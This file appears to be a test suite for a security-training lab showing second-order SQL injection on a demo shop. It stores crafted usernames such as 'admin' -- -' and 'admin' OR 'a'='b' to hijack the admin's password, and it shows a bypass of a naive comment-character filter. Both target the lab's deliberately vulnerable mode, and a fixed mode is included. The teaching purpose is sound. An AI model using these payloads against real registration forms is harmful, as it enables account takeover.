import { after, beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { ORIGINS, cookiePair, demoFences, getPage, postForm, readTrace, restoreShopUsers, shopSql } from "./helpers.ts";

const base = (mode: string) => `${ORIGINS.shop}/v/sqli-second-order/${mode}`;
const HOSTILE = "admin' -- -";
const NEW_PASSWORD = "taken-over-2026";

beforeEach(restoreShopUsers);
after(restoreShopUsers);

const register = (mode: string, customer: string) => postForm(`${base(mode)}/register`, { customer, address: "mallory@example.com", secret: "x" });
const changePassword = (mode: string, cookie: string, secret: string) => postForm(`${base(mode)}/account/password`, { secret }, cookie);
const signIn = (mode: string, customer: string, secret: string) => postForm(`${base(mode)}/login`, { customer, secret });

/** Registers `name`, changes the password to NEW_PASSWORD and returns the change's response. */
async function registerAndChange(mode: string, name: string) {
  const reg = await register(mode, name);
  assert.equal(reg.status, 303, reg.text);
  assert.equal(reg.location, "account");
  const cookie = cookiePair(reg);
  assert.match(cookie, /^nordvik_session=[0-9a-f]{64}$/);
  return { cookie, changed: await changePassword(mode, cookie, NEW_PASSWORD) };
}

test("vulnerable: a stored username rewrites the admin's password, and the admin back office opens", async () => {
  const { changed } = await registerAndChange("vulnerable", HOSTILE);
  assert.equal(changed.status, 303);
  assert.equal(changed.location, `${new URL(base("vulnerable")).pathname}/account?changed=1`);
  // The change renews the session (CR5): the account page opens with the new cookie.
  const account = await getPage(`${base("vulnerable")}/account?changed=1`, cookiePair(changed));
  assert.match(account.text, /Your password has been changed\./);
  const r = await signIn("vulnerable", "admin", NEW_PASSWORD);
  assert.equal(r.status, 303, r.text);
  assert.equal(r.location, "admin");
  const office = await getPage(`${base("vulnerable")}/admin`, cookiePair(r));
  assert.match(office.text, /Welcome back, admin/);
  // The old admin password no longer works.
  assert.match((await signIn("vulnerable", "admin", "nordvik-admin-demo-only")).text, /Invalid username or password\./);
});

test("vulnerable: sign-up is safe, a duplicate is refused, and the password page needs a session", async () => {
  assert.equal((await register("vulnerable", HOSTILE)).status, 303);
  const again = await register("vulnerable", HOSTILE);
  assert.equal(again.status, 200);
  assert.match(again.text, /That username is taken\./);
  assert.match((await register("vulnerable", "admin")).text, /That username is taken\./);
  assert.equal(await shopSql("SELECT COUNT(*) FROM users WHERE username = 'admin'"), "1\n");
  const anon = await getPage(`${base("vulnerable")}/account/password`);
  assert.equal(anon.status, 303);
  assert.match(anon.location, /(^|\/)login$/);
  const form = await (await fetch(`${base("vulnerable")}/register`)).text();
  const inputs = [...form.matchAll(/<input [^>]*>/g)].map((m) => m[0]);
  assert.deepEqual(inputs.map((i) => /name="(\w+)"/.exec(i)?.[1]), ["customer", "address", "secret"]);
  for (const input of inputs) {
    for (const attr of ['autocomplete="off"', "data-1p-ignore", "data-bwignore", 'data-lpignore="true"', 'data-form-type="other"', 'spellcheck="false"']) {
      assert.ok(input.includes(attr), `${input} has ${attr}`);
    }
  }
  assert.match(form, /<a href="\/v\/sqli-second-order\/vulnerable\/account\/password">Change password<\/a>/);
});

test("vulnerable: the trace shows the UPDATE with the stored name inside", async () => {
  const { changed } = await registerAndChange("vulnerable", "trace-marker-8' -- -");
  assert.equal(changed.status, 303);
  const event = await readTrace("sqli-second-order", (e) => e["kind"] === "sql" && String(e["detail"]).includes("UPDATE") && String(e["detail"]).includes("trace-marker-8"));
  assert.ok(String(event["detail"]).includes("WHERE username = 'trace-marker-8' -- -'"), JSON.stringify(event));
});

test("naive: comment characters are refused at sign-up, but a quote-and-OR name gets through", async () => {
  for (const name of [HOSTILE, "admin' #", "admin'/*"]) {
    const r = await register("naive", name);
    assert.equal(r.status, 200, name);
    assert.match(r.text, /Usernames can&#39;t contain --, # or \/\*\.|Usernames can't contain --, # or \/\*\./);
    assert.equal(r.setCookies.length, 0);
  }
  const { changed } = await registerAndChange("naive", "admin' OR 'a'='b");
  assert.equal(changed.location, `${new URL(base("naive")).pathname}/account?changed=1`);
  const r = await signIn("naive", "admin", NEW_PASSWORD);
  assert.equal(r.status, 303);
  assert.equal(r.location, "admin");
  assert.match((await getPage(`${base("naive")}/admin`, cookiePair(r))).text, /Welcome back, admin/);
});

test("fixed: the hostile name is stored, and only its own password changes", async () => {
  const { changed } = await registerAndChange("fixed", HOSTILE);
  assert.equal(changed.location, `${new URL(base("fixed")).pathname}/account?changed=1`);
  assert.match((await signIn("fixed", "admin", NEW_PASSWORD)).text, /Invalid username or password\./);
  const own = await signIn("fixed", HOSTILE, NEW_PASSWORD);
  assert.equal(own.status, 303);
  assert.equal(own.location, "account");
  assert.match((await getPage(`${base("fixed")}/account`, cookiePair(own))).text, /Welcome back, admin&#39; -- -|Welcome back, admin' -- -/);
  const old = await signIn("fixed", "admin", "nordvik-admin-demo-only");
  assert.equal(old.location, "admin");
});

test("fixed: changing the password ends the user's other sessions and renews this one (CR5)", async () => {
  const reg = await register("fixed", "erik.second");
  const first = cookiePair(reg);
  const other = await signIn("fixed", "erik.second", "x");
  assert.equal(other.status, 303, other.text);
  const second = cookiePair(other);
  assert.equal((await getPage(`${base("fixed")}/account`, second)).status, 200);
  const changed = await changePassword("fixed", first, NEW_PASSWORD);
  assert.equal(changed.status, 303);
  const renewed = cookiePair(changed);
  assert.match(renewed, /^nordvik_session=[0-9a-f]{64}$/, "the change hands this browser a new session");
  assert.notEqual(renewed, first);
  for (const old of [first, second]) {
    const r = await getPage(`${base("fixed")}/account`, old);
    assert.equal(r.status, 303, "an old session is gone");
  }
  const page = await getPage(`${base("fixed")}/account?changed=1`, renewed);
  assert.equal(page.status, 200);
  assert.match(page.text, /Your password has been changed\./);
});

test("the lesson's Demo is the Victim pane only, and its Vulnerable part walks to the back office", async () => {
  const lesson = "A03/sql-injection/second-order.md";
  assert.deepEqual(await demoFences(lesson), [], "no attacker-terminal step");
  assert.deepEqual(await demoFences(lesson, "victim-link"), ["account/password", "login", "account/password", "login"]);
  const victim = await demoFences(lesson, "victim");
  assert.deepEqual(victim.slice(0, 6), [HOSTILE, "mallory@example.org", "x", NEW_PASSWORD, "admin", NEW_PASSWORD]);
  // Naive: the plain name refused, then the comment-free name, its password change and the admin's sign-in.
  assert.deepEqual(victim.slice(6), ["admin' -- -3", "mallory@example.org", "x", "admin' OR 'a'='b", "x", "taken-over-naive", "admin", "taken-over-naive"]);
  // The walk as HTTP: sign up, open Change password, set the password, open the sign-in page, sign in as admin.
  const reg = await postForm(`${base("vulnerable")}/register`, { customer: HOSTILE, address: "mallory@example.org", secret: "x" });
  assert.equal(reg.status, 303, reg.text);
  const cookie = cookiePair(reg);
  assert.match((await getPage(`${base("vulnerable")}/account/password`, cookie)).text, /Change your password/);
  assert.equal((await changePassword("vulnerable", cookie, NEW_PASSWORD)).status, 303);
  assert.match((await getPage(`${base("vulnerable")}/login`, cookie)).text, /name="customer"/, "the sign-in page shows its form to a signed-in customer");
  const admin = await signIn("vulnerable", "admin", NEW_PASSWORD);
  assert.equal(admin.location, "admin");
  assert.match((await getPage(`${base("vulnerable")}/admin`, cookiePair(admin))).text, /Welcome back, admin/);
});

test("naive, as the lesson walks it: the refused name, then the bypass on the refused page's kept address, lands in the back office", async () => {
  const refused = await postForm(`${base("naive")}/register`, { customer: "admin' -- -3", address: "mallory@example.org", secret: "x" });
  assert.equal(refused.status, 200);
  assert.match(refused.text, /Usernames can(&#39;|')t contain --, # or \/\*\./);
  assert.match(refused.text, /name="address" value="mallory@example\.org"/, "the refused page keeps the address the next step relies on");
  assert.equal(refused.setCookies.length, 0);
  const reg = await postForm(`${base("naive")}/register`, { customer: "admin' OR 'a'='b", address: "mallory@example.org", secret: "x" });
  assert.equal(reg.status, 303, reg.text);
  assert.equal((await changePassword("naive", cookiePair(reg), "taken-over-naive")).status, 303);
  const admin = await signIn("naive", "admin", "taken-over-naive");
  assert.equal(admin.location, "admin");
  assert.match((await getPage(`${base("naive")}/admin`, cookiePair(admin))).text, /Welcome back, admin/);
});
